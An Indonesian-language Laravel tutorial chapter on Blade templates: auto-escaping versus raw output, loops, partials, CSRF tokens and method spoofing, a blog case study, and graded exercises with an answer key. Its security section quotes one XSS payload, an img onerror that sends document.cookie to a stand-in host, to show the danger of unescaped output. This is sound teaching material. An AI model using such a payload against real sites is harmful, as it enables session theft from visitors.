# 74. Blade Template

> **Fase 7: FRONTEND LARAVEL**  
> **Acuan versi:** Laravel 13, PHP 8.4+, PostgreSQL, Tailwind CSS v4, Alpine.js 3.x, Vite.

---

## 1. Gambaran Besar

Di Fase 5 dan Fase 6 kamu sudah melihat bagaimana controller mengolah data dari database dan mengembalikan HTML ke browser. Kalau kamu masih mencampur tag `<?php echo htmlspecialchars($judul); ?>` langsung di dalam HTML, file tampilan akan cepat berantakan, penuh kode berulang, dan rawan lupa mengamankan output sehingga membuka celah serangan XSS.

Blade adalah mesin pembuat tampilan (*templating engine*) bawaan Laravel yang membuat kode HTML tetap bersih, mudah dibaca, dan aman secara bawaan. Dengan memahami Blade, kamu bisa menampilkan data, melakukan perulangan, percabangan, dan mengirim form dengan sintaks singkat tanpa mengorbankan keamanan server-side.

---

## 2. Analogi Dunia Nyata

Bayangkan sebuah **dapur restoran cepat saji dengan cetakan menu standar**:
- **Controller** adalah koki yang sudah selesai memasak dan menyiapkan bahan matang (judul artikel, isi, daftar komentar) di atas nampan.
- **File Blade (`.blade.php`)** adalah cetakan penyajian piring (template) yang sudah punya slot kosong bertuliskan "taruh judul di sini", "kalau ada diskon tempel stiker ini".
- **Blade Compiler** adalah asisten penyaji yang menggabungkan bahan dari koki ke dalam cetakan, membungkus makanan berbahaya agar aman dimakan (*escaping*), lalu mengirim piring jadi (**HTML murni**) ke meja pelanggan (**browser**).

| Bagian Analogi | Bagian Teknis Asli |
| :--- | :--- |
| Koki menyiapkan bahan matang | Controller mengirim array data ke `view('...', [...])` |
| Cetakan piring dengan slot kosong | File `resources/views/artikel/index.blade.php` |
| Asisten penyaji yang merakit piring | Blade Compiler (`storage/framework/views/`) |
| Pembungkus makanan agar aman | `{{ $data }}` yang otomatis memanggil `htmlspecialchars()` |
| Piring jadi yang diterima pelanggan | Response HTML murni yang diterima browser |

---

## 3. Peta dari yang Sudah Kamu Tahu

Kamu sudah mengenal **JSX di React** dan **PHP native (`<?= htmlspecialchars(...) ?>`)** dari Fase 2 & 5.

| Di JavaScript / React (JSX) atau PHP Native | Di Laravel Blade | Status & Catatan Penting |
| :--- | :--- | :--- |
| JSX: `{title}` (otomatis escape di React) | `{{ $title }}` | **SAMA** secara keamanan (auto-escape), **BERBEDA** tempat eksekusi: Blade dirender di **server** menjadi HTML sebelum dikirim ke browser. |
| React: `dangerouslySetInnerHTML={{ __html: html }}` | `{!! $html !!}` | **SAMA-SAMA BERBAHAYA** jika diisi input user tanpa sanitasi (rawan XSS). |
| PHP native: `<?php if ($a): ?> ... <?php endif; ?>` | `@if ($a) ... @endif` | **SAMA** logikanya, Blade jauh lebih ringkas dan rapi. |
| React: `items.map(item => ...)` | `@foreach ($items as $item) ... @endforeach` | **BERBEDA**: Blade punya `@forelse ... @empty ... @endforelse` untuk menangani array kosong tanpa `if` tambahan. |
| PHP native: `require __DIR__ . '/header.php';` | `@include('partials.header')` | **BERBEDA**: `@include` otomatis mewarisi variabel view induk dan memakai titik (`.`) sebagai pemisah folder. |
| React SPA / REST API: kirim token di header / cookie | `@csrf` dan `@method('PUT')` di `<form>` | **BERBEDA**: Form HTML biasa hanya mendukung GET & POST, serta butuh token CSRF agar Laravel tidak menolak request dengan error **419 Page Expired**. |

---

## 4. Konsep Inti, Langkah demi Langkah

### 4.1 Menampilkan Data: `{{ }}` vs `{!! !!}`

Semua file Blade disimpan di `resources/views/` dengan ekstensi `.blade.php`.

```blade
{{-- Ini komentar Blade: TIDAK akan muncul di "View Page Source" browser --}}
<!-- Ini komentar HTML: MASIH muncul di browser -->

<h1>{{ $judul }}</h1>
<div>{!! $kontenHtml !!}</div>
```

Penjelasan baris per baris:
- `{{-- ... --}}`: Komentar khusus Blade. Dihapus total saat dikompilasi ke PHP, jadi tidak membebani ukuran HTML dan tidak bisa diintip lewat Inspect Element.
- `{{ $judul }}`: Mencetak variabel `$judul` dan **otomatis membungkusnya dengan `e()` (`htmlspecialchars`)**. Jika `$judul` berisi `<script>alert(1)</script>`, browser menampilkannya sebagai teks biasa, bukan mengeksekusinya.
- `{!! $kontenHtml !!}`: Mencetak isi variabel **apa adanya tanpa escaping**. Hanya boleh dipakai untuk HTML yang kamu buat sendiri atau sudah disanitasi ketat (misalnya hasil editor teks kaya yang sudah dibersihkan di server).

### 4.2 Percabangan & Perulangan (`@if`, `@auth`, `@foreach`, `@forelse`, `$loop`)

```blade
@auth
    <p>Halo, {{ auth()->user()->name }}!</p>
@endauth

@guest
    <p>Silakan login untuk berkomentar.</p>
@endguest

@forelse ($articles as $article)
    <article class="{{ $loop->first ? 'border-t-0' : 'border-t' }}">
        <span>#{{ $loop->iteration }} dari {{ $loop->count }}</span>
        <h2>{{ $article->title }}</h2>
    </article>
@empty
    <p>Belum ada artikel yang diterbitkan.</p>
@endforelse
```

Penjelasan:
- `@auth` / `@guest`: Mengecek apakah user sedang login (sesuai sesi autentikasi Laravel) tanpa perlu menulis `@if (auth()->check())`.
- `@forelse ... @empty ... @endforelse`: Gabungan `if (count > 0)` dan `foreach`. Jika `$articles` kosong, blok `@empty` otomatis tampil.
- `$loop`: Variabel spesial yang otomatis tersedia di dalam `@foreach` / `@forelse`. Properti yang paling sering dipakai: `$loop->iteration` (mulai dari 1), `$loop->index` (mulai dari 0), `$loop->first`, `$loop->last`, dan `$loop->count`.

### 4.3 Memecah Tampilan dengan `@include`

```blade
@include('partials.alert', ['type' => 'success'])
```

Baris ini menyisipkan file `resources/views/partials/alert.blade.php` dan meneruskan variabel tambahan `$type`. Semua variabel dari view utama juga otomatis terbaca di partial.

### 4.4 `@csrf` dan `@method`: Wajib di Form HTML

```blade
<form action="{{ route('articles.update', $article) }}" method="POST">
    @csrf
    @method('PUT')
    <input type="text" name="title" value="{{ old('title', $article->title) }}">
    <button type="submit">Simpan Perubahan</button>
</form>
```

Penjelasan:
- `@csrf`: Menghasilkan `<input type="hidden" name="_token" value="...">`. Laravel mencocokkan token ini dengan token di sesi server untuk memastikan form benar-benar dikirim dari halaman aplikasimu, bukan dari situs jebakan pihak ketiga (**Cross-Site Request Forgery**).
- **Kapan error `419 Page Expired` muncul?**
  1. Kamu lupa menulis `@csrf` di dalam `<form method="POST">`.
  2. Tab browser dibiarkan terbuka terlalu lama sampai sesi kedaluwarsa (`SESSION_LIFETIME` di `.env` habis), lalu kamu menekan tombol submit.
  3. Cookie sesi gagal tersimpan (misalnya salah konfigurasi `SESSION_DOMAIN` atau `SESSION_SECURE_COOKIE`).
- `@method('PUT')`: Form HTML standar **hanya mendukung `GET` dan `POST`**. Untuk route `PUT`, `PATCH`, atau `DELETE`, tulis `method="POST"` di tag `<form>`, lalu tambahkan `@method('PUT')` (atau `'PATCH'` / `'DELETE'`). Laravel membaca hidden input `_method` ini untuk mengarahkan ke route yang sesuai.

### 4.5 Perjalanan Sebuah Request Blade

```text
[Alur Normal]
Browser (GET /articles)
  → Laravel Router (routes/web.php)
  → ArticleController@index (ambil data dari PostgreSQL lewat Eloquent)
  → view('articles.index', compact('articles'))
  → Blade Compiler mengubah .blade.php menjadi PHP ter-cache (storage/framework/views)
  → HTML murni dikirim ke browser → Tampil di layar

[Alur Gagal — Lupa @csrf saat Submit Form]
Browser (POST /articles) tanpa _token
  → Middleware CSRF Laravel memeriksa request
  → Token tidak ada / tidak cocok dengan sesi
  → Controller TIDAK dijalankan
  → Laravel langsung mengembalikan HTTP 419 Page Expired
```

---

## 5. Studi Kasus Utama: Halaman Daftar dan Detail Artikel Blog

Cerita: Kita membangun halaman daftar artikel blog beserta halaman detailnya. Artikel punya judul, ringkasan, isi HTML sederhana dari editor admin (yang sudah dibersihkan), status publish, serta tombol hapus khusus user yang sudah login.

### Langkah 1: Route dan Controller Dasar

Buat route di `routes/web.php`:

```php
<?php

use App\Http\Controllers\ArticleController;
use Illuminate\Support\Facades\Route;

Route::get('/articles', [ArticleController::class, 'index'])->name('articles.index');
Route::get('/articles/{article}', [ArticleController::class, 'show'])->name('articles.show');
Route::delete('/articles/{article}', [ArticleController::class, 'destroy'])
    ->middleware('auth')
    ->name('articles.destroy');
```

Buat controller di `app/Http/Controllers/ArticleController.php`:

```php
<?php

declare(strict_types=1);

namespace App\Http\Controllers;

use App\Models\Article;
use Illuminate\Http\RedirectResponse;
use Illuminate\View\View;

class ArticleController extends Controller
{
    public function index(): View
    {
        $articles = Article::query()
            ->where('is_published', true)
            ->latest()
            ->get();

        return view('articles.index', [
            'articles' => $articles,
        ]);
    }

    public function show(Article $article): View
    {
        return view('articles.show', [
            'article' => $article,
        ]);
    }

    public function destroy(Article $article): RedirectResponse
    {
        $article->delete();

        return redirect()
            ->route('articles.index')
            ->with('success', 'Artikel berhasil dihapus.');
    }
}
```

### Langkah 2: View Daftar Artikel (`resources/views/articles/index.blade.php`)

```blade
<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Daftar Artikel Blog</title>
</head>
<body>
    <h1>Blog Kampus</h1>

    @include('partials.flash')

    @auth
        <p>Masuk sebagai: <strong>{{ auth()->user()->name }}</strong></p>
    @else
        <p>Kamu membaca sebagai tamu.</p>
    @endauth

    @forelse ($articles as $article)
        <article style="margin-bottom: 1.5rem; padding-bottom: 1rem; border-bottom: 1px solid #ddd;">
            <small>Artikel #{{ $loop->iteration }} dari {{ $loop->count }}</small>
            <h2>
                <a href="{{ route('articles.show', $article) }}">
                    {{ $article->title }}
                </a>
            </h2>
            <p>{{ $article->excerpt }}</p>
        </article>
    @empty
        <p>Belum ada artikel yang tersedia saat ini.</p>
    @endforelse
</body>
</html>
```

### Langkah 3: Partial Flash Message (`resources/views/partials/flash.blade.php`)

```blade
@if (session('success'))
    <div style="padding: 0.75rem; background: #dcfce7; color: #166534; margin-bottom: 1rem;">
        {{ session('success') }}
    </div>
@endif
```

### Langkah 4: View Detail Artikel (`resources/views/articles/show.blade.php`)

```blade
<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <title>{{ $article->title }}</title>
</head>
<body>
    <a href="{{ route('articles.index') }}">&larr; Kembali ke daftar</a>

    <h1>{{ $article->title }}</h1>
    <p><small>Diterbitkan: {{ $article->created_at->format('d M Y') }}</small></p>

    {{-- Gunakan {!! !!} HANYA jika $article->body sudah disanitasi sebelum disimpan --}}
    <div>
        {!! $article->body !!}
    </div>

    @auth
        <form action="{{ route('articles.destroy', $article) }}" method="POST" style="margin-top: 2rem;">
            @csrf
            @method('DELETE')
            <button type="submit">Hapus Artikel</button>
        </form>
    @endauth
</body>
</html>
```

**Tebak dulu:**
1. Jika ada user jahil mengisi judul artikel dengan `<script>alert('hack')</script>` lalu ditampilkan memakai `{{ $article->title }}`, apa yang muncul di browser?
2. Jika di view detail kamu menghapus `@method('DELETE')` tetapi tetap memakai `method="POST"`, apa yang terjadi saat tombol "Hapus Artikel" diklik?

*Jawaban:*
1. Browser menampilkan teks literal `<script>alert('hack')</script>` tanpa menjalankan JavaScript-nya, karena `{{ }}` mengubah `<` menjadi `&lt;` dan `>` menjadi `&gt;`.
2. Laravel akan memunculkan error **405 Method Not Allowed** karena URL `/articles/{article}` tidak punya route untuk `POST`, hanya `GET` dan `DELETE`.

**Cara menjalankan:**
Pastikan PostgreSQL berjalan dan migrasi tabel `articles` sudah dijalankan (`php artisan migrate`), lalu jalankan:
```bash
php artisan serve
```
Buka `http://127.0.0.1:8000/articles` di browser.

---

## 6. Cek di Browser / Terminal / Database

1. **Lihat HTML hasil kompilasi di browser:** Klik kanan halaman → **View Page Source**. Perhatikan bahwa semua `@forelse`, `@csrf`, `@method`, dan `{{-- komentar --}}` sudah hilang — yang tersisa murni HTML dan input `<input type="hidden" name="_token" ...>`.
2. **Cek daftar route di terminal:**
   ```bash
   php artisan route:list --path=articles
   ```
   Pastikan `DELETE articles/{article}` terdaftar dengan nama `articles.destroy`.
3. **Debug cepat di Blade:** Kamu bisa menaruh `@dd($articles)` sementara di dalam file `.blade.php` untuk menghentikan eksekusi dan menginspeksi isi variabel. Jangan lupa hapus sebelum selesai.
4. **Jika tampilan tidak berubah setelah diedit:** Bersihkan cache view dengan `php artisan view:clear`.

---

## 7. Kesalahan Umum

### Kesalahan 1: Lupa `@csrf` di Form POST/PUT/DELETE
- **Kode salah:**
  ```blade
  <form action="{{ route('articles.destroy', $article) }}" method="POST">
      @method('DELETE')
      <button type="submit">Hapus</button>
  </form>
  ```
- **Gejala:** Saat tombol diklik, muncul halaman error **419 Page Expired**.
- **Penyebab:** Middleware verifikasi CSRF Laravel menolak setiap request non-GET yang tidak menyertakan `_token` valid.
- **Versi benar:** Selalu sertakan `@csrf` di dalam setiap `<form>` dengan method selain `GET`.

### Kesalahan 2: Memakai `{!! !!}` untuk Input User Mentah
- **Kode salah:**
  ```blade
  <p>Komentar: {!! $comment->body !!}</p>
  ```
- **Gejala:** Halaman bisa menjalankan script asing atau tampilannya rusak jika user memasukkan tag HTML sembarangan.
- **Penyebab:** `{!! !!}` mematikan perlindungan escaping Blade.
- **Versi benar:** Gunakan `{{ $comment->body }}`. Jika butuh baris baru dari textarea, gunakan `{!! nl2br(e($comment->body)) !!}` (`e()` meng-escape dulu, baru `nl2br()` mengubah enter menjadi `<br>`).

### Kesalahan 3: Salah Menulis Nama File atau Path View
- **Kode salah:**
  `return view('articles/show.blade.php');`
- **Gejala:** Error `InvalidArgumentException: View [articles/show.blade.php] not found.`
- **Penyebab:** Helper `view()` tidak menerima ekstensi `.blade.php` dan konvensinya memakai titik (`.`) untuk pemisah subfolder.
- **Versi benar:** `return view('articles.show');`.

---

## 8. Keamanan dan Keterkaitan

- **XSS (Cross-Site Scripting):** Jika kolom komentar memakai `{!! $comment !!}` dan penyerang mengirim `<img src=x onerror="fetch('https://jahat.test/?c='+document.cookie)">`, script berjalan di browser setiap pengunjung. Pertahanan utamanya: **selalu pakai `{{ }}`** untuk semua data dari pengguna.
- **CSRF:** Tanpa `@csrf`, situs lain bisa membuat form tersembunyi yang mengirim `POST` ke aplikasimu memakai cookie sesi browser korban.
- **Keterkaitan:** Blade yang kamu pelajari di sini adalah fondasi sebelum kita memecah UI menjadi komponen yang bisa dipakai ulang di **Materi 75 (Blade Components)**. Jika nanti di Fase 8 kamu membangun REST API untuk React/Expo, Blade tidak dipakai di API — API hanya mengirim JSON, sedangkan dashboard admin tetap memakai Blade.

---

## 9. Latihan Bertingkat

**Kasus Baru:** Halaman **Katalog Buku Perpustakaan** (berbeda dari blog). Data `$books` berisi koleksi buku dengan kolom `title`, `author`, `stock` (integer), dan `synopsis`.

### Level 1 (Mudah)
Tampilkan daftar `$books` menggunakan `@forelse`. Untuk setiap buku, tampilkan nomor urut (`$loop->iteration`), judul buku dengan `{{ }}`, dan nama penulis. Jika kosong, tampilkan pesan `"Belum ada buku terdaftar."`

### Level 2 (Sedang)
Tambahkan badge teks status stok di sebelah judul: jika `$book->stock > 0` tampilkan `"Tersedia (X eksemplar)"`, jika `0` tampilkan `"Sedang Habis"`. Tambahkan juga form tombol "Pinjam" (`POST` ke `route('books.borrow', $book)`) yang hanya muncul untuk user yang sudah login (`@auth`) dan stoknya lebih dari 0.

### Level 3 (Menantang)
Buat halaman detail buku `resources/views/books/show.blade.php` tanpa kerangka kode:
- Tampilkan sinopsis yang mendukung baris baru (`Enter`) secara aman dari XSS (tidak boleh langsung `{!! $book->synopsis !!}`).
- Sediakan form untuk mengubah status buku menggunakan method `PATCH` ke `route('books.update', $book)` yang memuat `@csrf` dan `@method('PATCH')`.
- Pisahkan bagian alert flash message ke file partial tersendiri lalu panggil dengan `@include`.

<details>
<summary>Petunjuk (Hint)</summary>

- Level 1: Ingat pasangan `@forelse ($books as $book)` ... `@empty` ... `@endforelse`.
- Level 2: Kamu bisa menggabungkan `@auth` dan `@if ($book->stock > 0)`. Jangan lupa `@csrf` di form.
- Level 3: Untuk baris baru yang aman dari XSS, gabungkan `e(...)` di dalam `nl2br(...)`.

</details>

---

## 10. Cek Pemahaman

1. Apa perbedaan output antara `{{ $teks }}` dan `{!! $teks !!}` jika `$teks` bernilai `<b>Halo</b>`?
2. Kapan error `419 Page Expired` muncul di Laravel, dan bagaimana cara mencegahnya pada form biasa?
3. Kenapa di Blade kita tetap menulis `method="POST"` pada tag `<form>` padahal ingin mengirim request `DELETE`?
4. Apa keunggulan `@forelse` dibanding `@foreach` biasa?
5. **Jelaskan dengan kata-katamu sendiri:** Mengapa kode Blade seperti `@if` dan `{{ $judul }}` tidak bisa dilihat oleh pengguna lewat "Inspect Element" atau "View Page Source" di browser?

---

## 11. Ringkasan Cepat

- `{{ $var }}` otomatis melakukan escaping (aman dari XSS); `{!! $var !!}` tidak melakukan escaping (berbahaya untuk input user).
- Komentar `{{-- ... --}}` hilang saat dirender; `<!-- ... -->` tetap terkirim ke browser.
- Gunakan `@forelse ... @empty ... @endforelse` untuk loop data yang mungkin kosong, dan manfaatkan `$loop` untuk indeks/posisi.
- Gunakan `@auth` dan `@guest` untuk membedakan tampilan user yang login dan tamu.
- Setiap `<form>` selain `GET` **wajib** memiliki `@csrf`, atau Laravel mengembalikan error `419 Page Expired`.
- Untuk method `PUT`, `PATCH`, atau `DELETE`, set `<form method="POST">` lalu tambahkan `@method('...')`.
- Pecah potongan tampilan berulang ke file partial dan panggil dengan `@include('folder.nama')`.

---

**Materi berikutnya:** [75. Blade Components](./75-blade-components.md). Setelah paham sintaks dasar Blade dan `@include`, kita akan belajar cara membuat komponen UI (seperti tombol, alert, dan kartu) yang punya properti dan slot rapi seperti komponen di React.

---

<details>
<summary>Kunci Jawaban Latihan Bertingkat</summary>

### Level 1
```blade
@forelse ($books as $book)
    <div>
        <span>{{ $loop->iteration }}.</span>
        <strong>{{ $book->title }}</strong> — {{ $book->author }}
    </div>
@empty
    <p>Belum ada buku terdaftar.</p>
@endforelse
```

### Level 2
```blade
@forelse ($books as $book)
    <div style="margin-bottom: 1rem;">
        <strong>{{ $book->title }}</strong> ({{ $book->author }})
        @if ($book->stock > 0)
            <span>— Tersedia ({{ $book->stock }} eksemplar)</span>
        @else
            <span>— Sedang Habis</span>
        @endif

        @auth
            @if ($book->stock > 0)
                <form action="{{ route('books.borrow', $book) }}" method="POST" style="display: inline;">
                    @csrf
                    <button type="submit">Pinjam</button>
                </form>
            @endif
        @endauth
    </div>
@empty
    <p>Belum ada buku terdaftar.</p>
@endforelse
```

### Level 3
File `resources/views/partials/alert.blade.php`:
```blade
@if (session('status'))
    <div class="alert">{{ session('status') }}</div>
@endif
```
File `resources/views/books/show.blade.php`:
```blade
@include('partials.alert')

<h1>{{ $book->title }}</h1>
<p>Penulis: {{ $book->author }}</p>

{{-- Aman: e() meng-escape tag berbahaya terlebih dahulu, baru nl2br() mengubah enter menjadi <br> --}}
<div>{!! nl2br(e($book->synopsis)) !!}</div>

@auth
    <form action="{{ route('books.update', $book) }}" method="POST">
        @csrf
        @method('PATCH')
        <input type="text" name="title" value="{{ old('title', $book->title) }}">
        <button type="submit">Perbarui Buku</button>
    </form>
@endauth
```

</details>
